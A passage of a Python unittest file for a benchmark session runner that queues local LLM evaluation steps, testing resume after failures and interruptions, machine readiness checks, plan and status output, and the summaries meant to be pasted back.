        # The same command again repeats nothing.
        code, said = self.call()
        self.assertEqual((code, self.started(), len(self.events("fetch")), len(self.events("compare"))), (0, ["quick", "pair", "ladder", "speed"], 2, 1))
        self.assertIn("[1/6] quick · index · done", said)
        self.assertIn(", earlier", said)

    def test_a_step_that_failed_is_reported_and_the_session_goes_on_to_what_does_not_wait_for_it(self):
        self.mark("refuse-quick")
        code, said = self.call(steps=EVERY_KIND)
        self.assertEqual(code, 2)
        self.assertEqual(self.started(), ["quick", "ladder", "speed"])  # the standard runs wait for the quick one, the others do not
        self.assertEqual(self.states(), {"quick": "failed", "pair": "blocked", "versus": "blocked", "get-q8": "done", "ladder": "done", "speed": "done"})
        self.assertIn("[1/6] quick · index · FAILED (exit 2)", said)
        self.assertIn("  | capability index: refused for a test", said)  # the end of its log is in the text to paste back
        self.assertIn("[2/6] pair · index-batch · not run: needs quick, which failed", said)
        self.assertIn("[3/6] versus · compare · not run: needs pair, which did not run", said)
        self.assertIn("The session ended with 3 of 6 steps done. Not done: quick (failed), pair (not run), versus (not run).", said)
        self.assertIn("the same command tries quick again and goes on to what waits for it", said)
        # The same command tries the failed step once more, and leaves it alone after that.
        code, said = self.call()
        self.assertEqual((code, self.started()), (2, ["quick", "ladder", "speed", "quick"]))
        self.assertEqual(self.states()["quick"], "left")
        self.assertEqual(said.count("\nstand-in for index: quick\n"), 1)  # the log keeps both tries, and only the new one is shown as it comes
        self.assertEqual(self.where.log(self.queue()["steps"][0]).read_text().count("stand-in for index: quick"), 2)
        code, said = self.call()
        self.assertEqual((code, len(self.started())), (2, 4))
        self.assertRegex(said, r"FAILED \(exit 2\) · \d s · 2 tries: failed 2 times and is not tried again. --retry-failed tries it once more")
        # Once what made it fail is gone, --retry-failed runs it and everything that waited.
        self.mark("refuse-quick", False)
        code, said = self.call("run", "--retry-failed")
        self.assertEqual((code, self.started()[4:]), (0, ["quick", "pair"]))
        self.assertEqual(set(self.states().values()), {"done"})

    def test_a_comparison_runs_on_what_its_runs_left_also_when_one_ended_without_a_full_index(self):
        self.mark("incomplete-pair")  # the batch ends with 2, as it does when one model has no full index, and leaves both runs
        code, said = self.call(steps=EVERY_KIND[:3] + [step("after", "speed-grid", needs=["pair"], model="lfm3-1.7b")])
        self.assertEqual(code, 2)
        self.assertEqual(self.states(), {"quick": "done", "pair": "failed", "versus": "done", "after": "blocked"})  # what needs the batch done still waits
        self.assertEqual(len(self.events("compare")), 1)
        # When the batch has run again, the comparison is of other runs than it read, and runs again.
        self.mark("incomplete-pair", False)
        code, said = self.call()
        self.assertEqual((code, len(self.events("compare")), self.started()), (0, 2, ["quick", "pair", "pair", "after"]))
        # Without two runs there is nothing to compare, and the step says so without calling anything.
        code, said = self.call(steps=[step("a", "index-batch", models=["lfm3-1.7b", "spark-x2.6-4b"]), step("v", "compare", runs=["a"])])
        for run in self.where.step(self.queue()["steps"][0]).glob("*/index-run.json"):
            run.unlink()
        state = json.loads(self.where.state.read_text())
        state["steps"].pop(self.queue()["steps"][1]["key"])
        self.where.state.write_text(json.dumps(state))
        code, said = self.call()
        self.assertEqual((code, len(self.events("compare"))), (2, 3))
        self.assertIn("Did not start: there are not two index runs to compare yet: a left 0", said)

    def test_ctrl_c_stops_the_running_step_in_order_and_the_same_command_continues(self):
        self.mark("slow-pair")
        begun = self.root / "started-pair"

        def interrupt():
            while not begun.exists():
                time.sleep(0.02)
            os.kill(os.getpid(), signal.SIGINT)  # as Ctrl-C at the terminal reaches this command

        presser = threading.Thread(target=interrupt)
        presser.start()
        code, said = self.call(steps=EVERY_KIND)
        presser.join()
        self.assertEqual(code, 3)
        self.assertEqual((self.started(), [event["step"] for event in self.events("stopped")]), (["quick", "pair"], ["pair"]))  # the script was told, once, and stopped itself
        self.assertEqual(self.states(), {"quick": "done", "pair": "stopped", "versus": "waiting", "get-q8": "waiting", "ladder": "waiting", "speed": "waiting"})
        self.assertIn("stopping pair in order. Its finished work is kept.", said)
        self.assertRegex(said, r"\[2/6\] pair · index-batch · stopped · \d s so far: the same command continues it")
        self.assertTrue(said.rstrip().endswith("Stopped. Nothing is lost: type the same command to continue where it stopped."))
        record = json.loads(self.where.state.read_text())["steps"][self.queue()["steps"][1]["key"]]
        self.assertEqual((record["exit_code"], record["failures"]), (3, 0))  # a stop is no failure, however often
        self.assertIs(signal.getsignal(signal.SIGINT), signal.default_int_handler)  # the command gave the signals back
        # The same command: the finished step is not repeated, the stopped one continues, the rest follows.
        self.mark("slow-pair", False)
        code, said = self.call()
        self.assertEqual((code, self.started()), (0, ["quick", "pair", "pair", "ladder", "speed"]))
        self.assertEqual(json.loads(self.where.state.read_text())["steps"][self.queue()["steps"][1]["key"]]["tries"], 2)

    def test_a_step_that_was_running_when_the_machine_went_down_continues(self):
        self.call(steps=EVERY_KIND[:1] + EVERY_KIND[5:])
        state = json.loads(self.where.state.read_text())
        speed = self.queue()["steps"][1]
        state["steps"][speed["key"]].update(state="running", pid=2 ** 22 + 7, ended=None, exit_code=None)  # as a reboot leaves it: running, by a process that is gone
        state["session"]["pid"] = 2 ** 22 + 8
        self.where.state.write_text(json.dumps(state))
        code, said = self.call("status")
        self.assertIn("not running", said.splitlines()[0])
        self.assertIn("stopped  speed", said)
        self.assertIn("To go on: python3 scripts/server_session.py", said)
        # A session that was killed leaves its step at work. Status says so, with the process to wait for.
        with mock.patch.object(session, "command_of", lambda pid: "python3 %s run" % session.SCRIPTS["speed-grid"] if pid == 2 ** 22 + 7 else ""):
            said = self.call("status")[1]
        self.assertRegex(said, r"running  speed +speed-grid +\d+ s +without a session, as process 4194311. Wait for it, or stop it in order with `kill -INT 4194311`")
        code, said = self.call()
        self.assertEqual((code, self.started()), (0, ["quick", "speed", "speed"]))

    def test_a_step_whose_definition_changed_runs_again_in_a_new_folder_and_the_old_one_is_kept(self):
        self.call(steps=EVERY_KIND)
        before = {one["id"]: one for one in self.queue()["steps"]}
        changed = [EVERY_KIND[0], {**EVERY_KIND[1], "args": {**EVERY_KIND[1]["args"], "components": ["ifbench", "mmlu_pro"]}}, *EVERY_KIND[2:],
                   step("new", "speed-grid", model="lfm3-1.7b")]
        code, said = self.call(steps=changed)
        self.assertEqual(code, 0)
        self.assertEqual(self.started()[4:], ["pair", "new"])  # the changed step and the new one; the comparison of the new runs follows
        self.assertEqual(len(self.events("compare")), 2)
        now = {one["id"]: one for one in self.queue()["steps"]}
        for name in ("pair", "versus"):
            self.assertNotEqual(before[name]["key"], now[name]["key"])
            self.assertTrue(self.where.step(before[name]).is_dir() and self.where.step(now[name]).is_dir())
        self.assertTrue((self.where.step(before["pair"]) / "spark-x2.6-4b-standard/index-run.json").is_file())
        self.assertIn("--components", self.events()[4]["words"])
        self.assertIn("Kept from earlier definitions of steps, untouched: steps/%s, steps/%s" % (before["pair"]["key"], before["versus"]["key"]), said)
        state = json.loads(self.where.state.read_text())
        self.assertEqual(state["steps"][before["pair"]["key"]]["state"], "done")
        # The old queue again finds its finished steps again: nothing runs.
        code, said = self.call(steps=EVERY_KIND)
        self.assertEqual((code, len(self.started())), (0, 6))

    def test_only_one_session_works_in_a_folder(self):
        self.where.folder.mkdir(parents=True)
        with file_lock(self.where.lock, blocking=False):
            code, said = self.call(steps=EVERY_KIND)
        self.assertEqual((code, self.started()), (2, []))
        self.assertIn("A session is already running in", said)
        self.assertIn("python3 scripts/server_session.py status", said)
        # A session that the state names and that is alive is found before any check is made.
        with mock.patch.object(session, "session_running", lambda state: 4242), mock.patch.object(session, "look", side_effect=AssertionError):
            code, said = self.call()
        self.assertEqual((code, self.started()), (2, []))
        self.assertIn("A session is already running in", said)

    def test_a_check_that_says_stop_keeps_the_session_from_starting_and_changes_nothing(self):
        self.facts.update(competing=True, tmux=False, python=["the benchmark tools (EvalScope) need Python 3.11 to 3.13 to be installed, and there is none"])
        code, said = self.call(steps=EVERY_KIND)
        self.assertEqual((code, self.started(), self.where.folder.exists()), (2, [], False))
        self.assertIn("Not started: deal with the checks marked STOP and type the command again. Nothing was changed.", said)
        for line in ("STOP  Another model server or benchmark is running", "STOP  The benchmark tools (EvalScope) need Python 3.11 to 3.13", "note  This is not inside tmux"):
            self.assertIn(line, said)  # all of it at once
        code, said = self.call("run", "--anyway")
        self.assertEqual((code, len(self.started())), (0, 4))
        # --anyway is for what the machine lacks. A name that the scripts do not know is the queue's fault, and it still starts nothing.
        self.facts = {**GOOD, "unknown": ["step quick: state.json is not a listed model. Listed: lfm3-1.7b"]}
        code, said = self.call("run", "--anyway", steps=[step("quick", "index", model="state.json")])
        self.assertEqual((code, len(self.started())), (2, 4))
        self.assertIn("STOP  step quick: state.json is not a listed model", said)

    def test_a_queue_that_is_refused_runs_nothing_and_says_what_to_paste_back(self):
        code, said = self.call(steps=[EVERY_KIND[0], step("x", "shell", command="id")])
        self.assertEqual((code, self.started(), self.where.folder.exists()), (2, [], False))
        self.assertIn("The queue file cannot be used, so nothing was run:\n  step x: unknown kind \"shell\"", said)
        self.assertIn("Paste these lines back.", said)
        for command in ("plan", "status", "summary"):
            self.assertEqual(self.call(command)[0], 2)

    def test_status_says_what_is_done_running_failed_and_left_while_a_session_runs(self):
        code, said = self.call("status", steps=EVERY_KIND)
        self.assertEqual(code, 0)
        self.assertIn("not started yet", said.splitlines()[0])
        self.mark("slow-pair")
        self.mark("refuse-speed")
        begun, seen = self.root / "started-pair", {}

        def look_in():
            while not begun.exists():
                time.sleep(0.02)
            lines = []  # the test is itself the session's process, so it says what another terminal would be told
            with mock.patch.object(session, "session_running", lambda state: 4242), mock.patch.object(session, "say", lambda text="": lines.append(text)):
                session.status(argparse.Namespace(queue=str(self.root / "queue.json"), folder=str(self.where.folder)))
            seen["status"] = "\n".join(lines)
            os.kill(os.getpid(), signal.SIGTERM)  # `kill` stops it as Ctrl-C does

        other = threading.Thread(target=look_in)
        other.start()
        code, _ = self.call()
        other.join()
        self.assertEqual(code, 3)
        lines = seen["status"].splitlines()
        self.assertIn("running, process 4242", lines[0])
        self.assertRegex(lines[1], r"^  done     quick +index +\d+ s")
        self.assertRegex(lines[2], r"^  running  pair +index-batch +\d+ s so far")
        self.assertIn("stand-in for batch: pair", lines[3])  # the last line of its log
        self.assertIn("Follow it: tail -f ", lines[4])
        self.assertRegex(lines[5], r"^  waits    versus +compare +after pair")
        self.mark("slow-pair", False)
        self.call()
        said = self.call("status")[1]
        self.assertRegex(said, r"FAILED   speed +speed-grid +\d+ s +the same command tries it again")
        self.assertIn("The text to paste back: ", said)

    def test_plan_prints_what_would_run_with_each_scripts_own_plan_and_changes_nothing(self):
        code, said = self.call("plan", steps=EVERY_KIND)
        self.assertEqual((code, self.started(), self.where.folder.exists()), (0, [], False))
        self.assertIn("Session   made-up: A made-up session.", said)
        self.assertIn("1. quick · index · runs\n   $ ", said)
        self.assertIn("2. pair · index-batch · runs after quick", said)
        self.assertIn("3. versus · compare · runs after pair\n   $ python3 scripts/capability_index.py compare <the runs of pair> ...\n   Reads finished runs and asks no model: seconds.", said)
        self.assertIn("5. ladder · setup-effects · runs after get-q8", said)
        for name in ("spark-x2.6-4b", "minicpm5-15b-a2.5b"):  # the batch's models, each with the index run's own plan; and the grid's
            self.assertIn("     | a made-up plan for %s" % name, said)
        self.assertEqual(said.count("What its script plans:"), 4)
        self.assertRegex(said, r"Downloads and disk \(rough\)\n  Model\.gguf +2\.6 GB   to fetch")
        self.assertIn("ok    Disk: about 24.0 GB needed, 400.0 GB free in", said)
        self.assertIn("Nothing was changed. To start: python3 scripts/server_session.py", said)
        # After a session, the plan says what is left.
        self.mark("refuse-speed")
        self.call()
        code, said = self.call("plan")
        self.assertIn("1. quick · index · done earlier, not run again", said)
        self.assertIn("6. speed · speed-grid · failed before, runs again", said)
        self.assertEqual(said.count("What its script plans:"), 1)


class CheckTests(made_index.WithTheEarlierDefinition, unittest.TestCase):
    def found(self, steps=EVERY_KIND, **facts):
        with tempfile.TemporaryDirectory() as temporary:
            queue = session.load_queue(queue_file(temporary, steps))
            facts = {**GOOD, "wants": {one["id"]: session.asks(one, index) for one in queue["steps"]}, **facts}
            return session.checks(queue, session.Where("/data/session"), facts)

    def lines(self, level, **facts):
        return [(text, fix) for kind, text, fix in self.found(**facts) if kind == level]

    def test_a_machine_that_is_ready_gets_no_stop_and_no_note(self):
        found = self.found()
        self.assertEqual({kind for kind, _, _ in found}, {"ok"})
        self.assertEqual([text for _, text, _ in found], [
            "Cards: 2 x NVIDIA GeForce RTX 4090 (24 GB), driver 570.86.16.", "A Python for the benchmark tools is here, or the tools are installed already.",
            "Docker is running.", "Disk: about 24.0 GB needed, 400.0 GB free in /data/session.", "No other model server or benchmark is running.",
            "Inside tmux: the session goes on when the connection drops."])

    def test_every_problem_is_said_with_its_fix(self):
        python = "the benchmark tools (Inspect) need Python 3.11 to 3.13 to be installed, and the Python that runs this command is 3.10 and there is no python3.11, " \
                 "python3.12 or python3.13 on the PATH. Any Python 3.11 to 3.13 will do, and it need not be the system's python3. Install one and run this again, " \
                 "or give the path of one that is there: --python /path/to/python3.13"
        second = EVERY_KIND + [step("second", "index", model="lfm3-1.7b", cards="1")]
        stops = {text: fix for kind, text, fix in self.found(second, python=[python], competing=True, free=(10e9, 1), left_running=[("pair", 4242)],
                                                             unknown=["step a: nobody-7b is not a listed model"], gpus=[{**GOOD["gpus"][0], "driver_version": "515.65.01"}]) if kind == "stop"}
        self.assertEqual(len(stops), 7)
        self.assertEqual(stops[python[0].upper() + python[1:] + "."], "As it says. This command takes the same --python and hands it to every step.")
        self.assertIn("Stop it first.", stops["Another model server or benchmark is running on this machine. Every step would wait 30 minutes for it and then give up."])
        self.assertIn("--folder", stops["Disk: about 24.0 GB are needed in /data/session and 10.0 GB are free."])
        # With one card the batch runs its models one after the other. A step that names a card that is not there cannot run.
        self.assertEqual([text for text, _ in self.lines("stop", gpus=GOOD["gpus"][:1])], [])
        self.assertIn("kill -INT 4242", stops["Step pair of an earlier call is still running as process 4242: the session around it ended and it did not."])
        self.assertIn("whoever wrote it", stops["step a: nobody-7b is not a listed model"])
        self.assertIn("Install a newer driver", stops["The NVIDIA driver is 515.65.01, and the pinned server needs R525 or newer."])
        self.assertIn("If a card is really gone", stops["The queue uses card 1, and nvidia-smi lists only 0."])
        # The tools on another disk than the session are checked there.
        self.assertEqual([text for text, _ in self.lines("stop", free_tools=(1e9, 2))], ["Disk: the benchmark tools need about 4.0 GB in /cache and 1.0 GB are free there."])
        self.assertEqual(self.lines("stop", free=(21e9, 1), free_tools=(5e9, 2)), [])
        # No card at all, and a machine that is not the server.
        self.assertIn("nvidia-smi lists no card, so every step would run on the processor.", [text for text, _ in self.lines("stop", kind="cpu", gpus=[])])
        self.assertIn("this command runs on Linux x86_64 and on Apple Silicon Macs", [text for text, _ in self.lines("stop", kind=None, kind_problem="this command runs on Linux x86_64 and on Apple Silicon Macs", gpus=[])])

    def test_what_does_not_stop_a_session_is_a_note_with_what_it_costs(self):
        notes = dict(self.lines("note", docker=False, tmux=False, competing=None, customer=["quick: this machine has 8 GB of memory"],
                                gpus=[{**gpu, "driver_version": "535.183.01", "memory.free": "9000" if gpu["index"] == "0" else "24100"} for gpu in GOOD["gpus"]]))
        self.assertEqual(len(notes), 6)
        self.assertIn("docker info", notes["Docker is not running. SciCode is left out of step quick, step pair, coding is not measured there, and the index is an estimate without it."])
        self.assertIn("tmux new -s infergrade", notes["This is not inside tmux. If this terminal closes or the connection drops, the running step is stopped. Nothing is lost, "
                                                      "but nothing runs until the command is typed again."])
        self.assertIn("The NVIDIA driver is 535.183.01. It works; R570 or newer is recommended.", notes)
        self.assertIn("Card 0 already has memory in use by another program. A model may not fit, and times are no evidence.", notes)
        self.assertIn("tau2 retail is left out and tool use is not measured in step quick: this machine has 8 GB of memory.", notes)
        self.assertEqual(self.lines("stop", docker=False, tmux=False, competing=None), [])
        # A component that needs Docker and was asked for by name is refused by its script, so that stops the session.
        named = [step("a", "index", model="lfm3-1.7b", components=["scicode", "ifbench"]), step("b", "index", model="lfm3-1.7b", components=["ifbench"]),
                 step("c", "index", model="lfm3-1.7b", terminal_bench="sample_12")]
        self.assertEqual([text for kind, text, _ in self.found(named, docker=False) if kind == "stop"],
                         ["Docker is not running, and SciCode and Terminal-Bench are asked for by name in step a, step c. The script refuses that without Docker."])

    def test_a_step_is_asked_what_it_needs_from_the_machine(self):
        with tempfile.TemporaryDirectory() as temporary:
            steps = {one["id"]: one for one in session.load_queue(queue_file(temporary, EVERY_KIND + [
                step("both", "index", model="ornith-1.5-35b-a3b", components=["ifbench"]), step("shared", "index", model="lfm3-1.7b", cards="1", share_machine=True),
                step("three", "index-batch", models=["lfm3-1.7b", "ornith-1.5-35b-a3b", "spark-x2.6-4b"])]))["steps"]}
        wants = {name: session.asks(one, index) for name, one in steps.items()}
        self.assertEqual((wants["quick"]["harnesses"], wants["quick"]["docker"], wants["quick"]["cards"], wants["quick"]["customer"]),
                         ({"evalscope", "inspect"}, ("left out", ["SciCode"]), ["0"], True))
        self.assertEqual((wants["both"]["cards"], wants["both"]["docker"], wants["both"]["customer"], wants["pair"]["cards"]), (["0", "1"], None, False, ["0"]))
        self.assertEqual((wants["speed"]["harnesses"], wants["ladder"]["harnesses"], wants["versus"]["harnesses"]), ({"aiperf", "evalscope"}, {"evalscope", "inspect"}, set()))
        # Two runs that share the machine each keep their tools in a folder of their own, as the index run does.
        cache = lane.default_cache()
        shared = [cache.with_name(cache.name + "-cards-%s" % card) for card in "01"]
        self.assertEqual(session.tool_folders(steps["quick"], index, ["0", "1"]), [cache])
        self.assertEqual(session.tool_folders(steps["pair"], index, ["0", "1"]), shared)
        self.assertEqual(session.tool_folders(steps["pair"], index, ["0"]), [cache])
        self.assertEqual(session.tool_folders(steps["three"], index, ["0", "1"]), shared + [cache])  # the model that needs both cards runs alone
        self.assertEqual(session.tool_folders(steps["shared"], index, ["0", "1"]), shared[1:])
        self.assertEqual((session.tool_folders(steps["versus"], index, ["0", "1"]), session.tool_folders(steps["get-q8"], index, ["0", "1"])), ([], []))

    def test_the_downloads_are_counted_once_for_the_whole_session(self):
        with tempfile.TemporaryDirectory() as temporary:
            queue, where = session.load_queue(queue_file(temporary, EVERY_KIND)), session.Where(Path(temporary) / "s")
            with mock.patch.object(lane, "default_cache", lambda: Path(temporary) / "no-tools-yet"), \
                    mock.patch.object(index, "runtime_pin", return_value={"size_bytes": 800_000_000}):  # a build may have no Linux archive yet
                with mock.patch.object(index, "runtime_pin", side_effect=index.IndexError_("no archive yet")):
                    unlisted = session.needed(queue, where, "cuda", ["0", "1"], True)
                self.assertIn(("the pinned llama-server", 0, "no pinned server is listed for this machine"), unlisted["lines"])
                found = session.needed(queue, where, "cuda", ["0", "1"], True)
                small, large = index.MODELS["spark-x2.6-4b"], index.MODELS["minicpm5-15b-a2.5b"]
                server = index.runtime_pin("cuda")["size_bytes"]
                self.assertEqual([line[:2] for line in found["lines"][:5]], [(small["file"], small["bytes"]), (large["file"], large["bytes"]), ("Model-Q8_0.gguf", 4000),
                                                                             ("Model-Q4_K_M.gguf", 2000), ("the pinned llama-server", server)])
                self.assertEqual((found["lines"][5][0], round(found["lines"][5][1] / 1e9, 6), found["lines"][5][2]), (
                    "benchmark tools", 7.2, "to install: 3 tool folders of about 2.4 GB with MRCR's conversations and SciCode's test data. Runs that share the machine each keep their own"))
                self.assertEqual(found["session_bytes"], small["bytes"] + large["bytes"] + 6000 + 2 * server + 6e9)  # the model that is also the customer counts once
                # A file that is there with the right size is not fetched again.
                where.files.mkdir(parents=True)
                (where.files / "Model-Q8_0.gguf").write_bytes(b"x" * 4000)
                again = session.needed(queue, where, "cuda", ["0", "1"], False)
                self.assertEqual((again["lines"][2], again["session_bytes"]), (("Model-Q8_0.gguf", 4000, "already here"), found["session_bytes"] - 4000))
                self.assertIn("3 tool folders of about 1.4 GB.", again["lines"][5][2])  # without Docker there is no SciCode to prepare

    def test_the_checks_look_at_this_machine_without_changing_it(self):
        with tempfile.TemporaryDirectory() as temporary:
            queue, where = session.load_queue(queue_file(temporary, EVERY_KIND[:1])), session.Where(Path(temporary) / "s")
            state = {"steps": {"gone": {"state": "running", "pid": 2 ** 22 + 9}, "here": {"id": "pair", "state": "running", "pid": 77}}}
            with mock.patch.object(index, "accelerator", lambda: "cuda"), mock.patch.object(index.packet, "inventory", lambda kind: {"gpus": GOOD["gpus"], "os": "Ubuntu", "docker": False}), \
                    mock.patch.object(lane, "competing_benchmark", lambda: True), mock.patch.object(index, "customer_problem", lambda kind, model, shared=False: "too little memory"), \
                    mock.patch.object(index, "harness_python_problem", lambda harnesses, requested, cache: "no Python for %s with %s" % (", ".join(sorted(harnesses)), requested)), \
                    mock.patch.object(session, "command_of", lambda pid: "python3 /x/scripts/capability_index_batch.py --models a" if pid == 77 else ""), \
                    mock.patch.dict(os.environ, {"TMUX": "/tmp/tmux-1000/default,1,0"}):
                facts = session.look(queue, where, state, "/opt/python3.12")
            self.assertEqual((facts["kind"], facts["docker"], facts["competing"], facts["tmux"], facts["left_running"]), ("cuda", False, True, True, [("pair", 77)]))
            # While a session is at work in the folder, its own step and its own model server are not problems of the machine.
            with mock.patch.object(session, "session_running", lambda state: 4242), mock.patch.object(lane, "competing_benchmark", lambda: True), \
                    mock.patch.object(session, "command_of", lambda pid: "python3 /x/scripts/capability_index_batch.py --models a"):
                during = session.look(queue, where, state)
            self.assertEqual((during["competing"], during["left_running"]), (False, []))
            self.assertIn(("note", "A session is at work in this folder now (process 4242), so its own model server is not counted as another one.", ""),
                          session.checks(queue, where, during))
            self.assertEqual((facts["python"], facts["customer"]), ([
                "--python /opt/python3.12 is not a Python that runs. Give the path of a Python 3.11 to 3.13, or leave --python out",
                "no Python for evalscope, inspect with /opt/python3.12"], ["quick: too little memory"]))
            self.assertEqual(session.machine_line(facts), "2 x NVIDIA GeForce RTX 4090 (24 GB), driver 570.86.16 · Ubuntu · Docker no")
            self.assertFalse(where.folder.exists())
            out = io.StringIO()
            with redirect_stdout(out):
                self.assertTrue(session.print_checks(session.checks(queue, where, facts)))
            self.assertLess(out.getvalue().index("STOP"), out.getvalue().index("note"))  # what stops the session comes first


class SummaryTests(Session):
    """The text to paste back, from reports that the scripts' own writers made of made-up runs."""

    def test_an_index_run_shows_its_headline_and_its_component_table_as_the_script_printed_them(self):
        steps = self.recorded(EVERY_KIND, quick="done")
        folder = self.index_run(self.where.step(steps["quick"]), "spark-x2.6-4b-q4_k_m", {"ifbench": 15, "mmlu_pro": 21, "bbeh_mini": 12})
        code, said = self.call("summary")
        self.assertEqual(code, 0)
        report = (folder / "index-report.txt").read_text().splitlines()
        lines = said.splitlines()
        self.assertEqual(lines[0], "======== InferGrade server session: paste from here ========")
        self.assertRegex(lines[1], r"^Session   made-up · queue [0-9a-f]{10} at commit abc1234 · written \d{4}-\d\d-\d\d \d\d:\d\d UTC$")
        self.assertEqual(lines[2:4], ["Machine   2 x NVIDIA GeForce RTX 4090 (24 GB), driver 570.86.16 · Ubuntu 22.04.5 LTS · Docker yes", "Steps     1 done · 5 not run · 38 min of step time"])
        self.assertEqual(lines[6], "[1/6] quick · index · done · 38 min")
        block = lines[7:lines.index("[2/6] pair · index-batch · not run yet") - 1]
        self.assertIn("[3/6] versus · compare · not run yet: after pair", lines)
        # The model, the setup, the whole INDEX block and the whole table, each line as it stands in the report.
        start, table = next(n for n, line in enumerate(report) if line.startswith("INDEX")), next(n for n, line in enumerate(report) if line.startswith("component "))
        wanted = [report[2], report[4], *report[start:report.index("", start)], *[line for line in report if line.startswith("  The index") and "erified: " in line[:40]],
                  *report[table:report.index("", table)]]
        self.assertEqual(block[:len(wanted)], ["    " + line for line in wanted])
        self.assertTrue(block[0].startswith("    Model     spark-x2.6-4b-q4_k_m"))
        self.assertTrue(any(line.split()[0] == "IFBench" and line.split()[2] == "50.0%" and "ifbench-30-v1" in line for line in block))
        self.assertTrue(any(line.startswith("    At the speed and reply lengths seen here, the components of this run would need about: quick ") for line in block[-3:-1]))  # what decides the next tier
        self.assertEqual(block[-1], "    6 lines under \"Read before using a score\" are in the full report. Full report: steps/%s/index-report.txt" % steps["quick"]["key"])
        self.assertLessEqual(len(block), session.MOST_LINES)
        self.assertNotIn("Read this as a candidate", said)  # the report's standing text stays in the report
        self.assertNotIn(str(Path.home()), said.replace(str(self.root), ""))
        self.assertEqual(said.splitlines()[-2], "======== end. The bundle with every report: %s ========" % session.tilde(self.where.bundle()))
        self.assertRegex(said.splitlines()[-1], r"^Bundle    .*session-bundle.tar.gz \(\d+(\.\d)? [KM]B\)$")
        self.assertEqual(self.where.summary.read_text(), "\n".join(lines[:-1]) + "\n")  # kept as a file, without the bundle's size

    def test_a_batch_shows_each_model_and_a_comparison_its_verdict_lines(self):
        steps = self.recorded(EVERY_KIND, quick="done", pair="done", versus="done")
        runs = [self.index_run(self.where.step(steps["pair"]) / name, name[:-9], passed, "quick") for name, passed in (
            ("minicpm5-15b-a2.5b-q4_k_m-standard", {"ifbench": 27, "mmlu_pro": 24}), ("spark-x2.6-4b-q4_k_m-standard", {"ifbench": 12, "mmlu_pro": 13}))]
        versus = self.where.step(steps["versus"])
        versus.mkdir(parents=True)
        out = io.StringIO()
        with redirect_stdout(out):
            self.assertEqual(index.main(["compare", *map(str, runs), "--json", str(versus / "compare.json"), "--html", str(versus / "compare.html")]), 0)
        (versus / "compare.txt").write_text(out.getvalue())
        said = self.call("summary")[1]
        block = said[said.index("[2/6] pair · index-batch · done · 38 min"):said.index("[3/6]")].splitlines()
        self.assertEqual([line.split()[1] for line in block if line.startswith("    Model ")], ["minicpm5-15b-a2.5b-q4_k_m", "spark-x2.6-4b-q4_k_m"])
        self.assertEqual(sum(line.startswith("    INDEX ") for line in block), 2)
        self.assertEqual(block[block.index(next(line for line in block if "Full report" in line)) + 1], "")  # an empty line between the two models
        self.assertEqual([line for line in block if "Full report" in line][0].split("Full report: ")[1], "steps/%s/minicpm5-15b-a2.5b-q4_k_m-standard/index-report.txt" % steps["pair"]["key"])
        verdict = next(line for line in out.getvalue().splitlines() if "  vs  " in line)
        self.assertIn("is higher", verdict)
        block = said[said.index("[3/6] versus · compare · done"):said.index("[4/6]")].splitlines()
        # What the comparison says about the runs, and each pair's verdict, as it printed them. Its table and its differences by component are left to the full comparison.
        self.assertEqual(block[1:], ["    " + index.capability_index_html.ALL_VERIFIED, "    Differences on the same questions (first minus second), with 95% intervals:", "    " + verdict.strip(),
                                     "    Full comparison: steps/%s/compare.txt and compare.html beside it" % steps["versus"]["key"], ""])
        self.assertTrue(all(line.strip() in map(str.strip, out.getvalue().splitlines()) for line in block[1:-2]))
        # A comparison that wrote no differences says in its own words why.
        (versus / "compare.json").unlink()
        (versus / "compare.txt").write_text("model  index\n\n%s\n" % index.NO_SHARED)
        self.assertIn("    %s" % index.NO_SHARED, self.call("summary")[1])

    def test_setup_effects_show_one_result_line_for_each_variant(self):
        steps = self.recorded(EVERY_KIND, ladder="done", **{"get-q8": "done"})
        folder = self.where.step(steps["ladder"])
        for tag, label, sha, wrong in (("q8", "m-q8_0", "a" * 64, range(80)), ("q4", "m-q4_k_m", "b" * 64, range(40, 140)), ("q2", "m-q2_k", "c" * 64, range(150))):
            made_effects.finished(folder / "runs" / tag / effects.PANELS[0], effects.PANELS[0], label, sha, wrong)
        effects.write_report(folder, effects.build_report([folder / "runs/q8"], [[folder / "runs/q4"], [folder / "runs/q2"]]))
        report = (folder / "effects-report.txt").read_text()
        said = self.call("summary")[1]
        block = said[said.index("[5/6] ladder · setup-effects · done"):said.index("[6/6]")].splitlines()
        self.assertEqual(block[1], "    Reference   m-q8_0, tolerated loss 3 points")
        results = [line.strip().replace("RESULT   ", "") for line in report.splitlines() if "RESULT" in line]
        self.assertEqual(len(results), 2)
        self.assertEqual(block[2:4], ["    m-q4_k_m: " + results[0], "    m-q2_k: " + results[1]])
        self.assertIn("loses", block[3])
        self.assertEqual(block[4], "    Full report: steps/%s/effects-report.txt" % steps["ladder"]["key"])

    def test_a_speed_grid_shows_its_table_and_what_makes_it_no_evidence(self):
        steps = self.recorded(EVERY_KIND, speed="failed")
        folder = self.where.step(steps["speed"])
        folder.mkdir(parents=True)
        fits = {"verdict": "fits", "low_bytes": 4 * 2**30, "high_bytes": 5 * 2**30}
        cells = [{"cell": "c8192-p1", "context": 8192, "parallel": 1, "fit": True, "predicted": fits, "state": "measured",
                  "figures": {"first_token_ms": {"p50": 410.0, "p95": 900.0}, "tokens_per_second_one": 151.2, "tokens_per_second_total": 140.9, "reading": None, "answered": 30, "scheduled": 30}},
                 {"cell": "c32768-p4", "context": 32768, "parallel": 4, "fit": False, "predicted": {**fits, "verdict": "may_fit"}, "state": "did_not_fit", "figures": None}]
        summary = {"version": grid.VERSION, "not_evidence": ["another program used card 0 while this ran"], "estimate": {"status": "estimated"}, "cells": cells,
                   "notes": [{"cells": "32,768 x 4", "note": "did not fit: cudaMalloc failed: out of memory"}],
                   "setup": {"model": {"label": "spark-x2.6-4b-q4_k_m", "sha256": "2" * 64, "bytes": 2600225280, "trained_context": 131072}, "gpu_layers": 99, "accelerator": "cuda",
                             "cards": "0", "runtime": "llama-cpp-b13368-linux-x86_64-cuda", "reply_tokens": 256, "quick": True, "memory_budget_is": "the memory of card 0",
                             "memory_budget_bytes": 24 * 2**30, "commit": "abc", "machine": {"gpus": [{"name": "NVIDIA GeForce RTX 4090"}], "system": "Linux"}}}
        (folder / "speed-grid-report.txt").write_text(grid.text_report(summary))
        (self.where.logs).mkdir()
        self.where.log(steps["speed"]).write_text("== 2026-01-01, try 1: python3 scripts/speed_grid.py run\n" + "".join("line %d\n" % number for number in range(40)))
        report = (folder / "speed-grid-report.txt").read_text().splitlines()
        said = self.call("summary")[1]
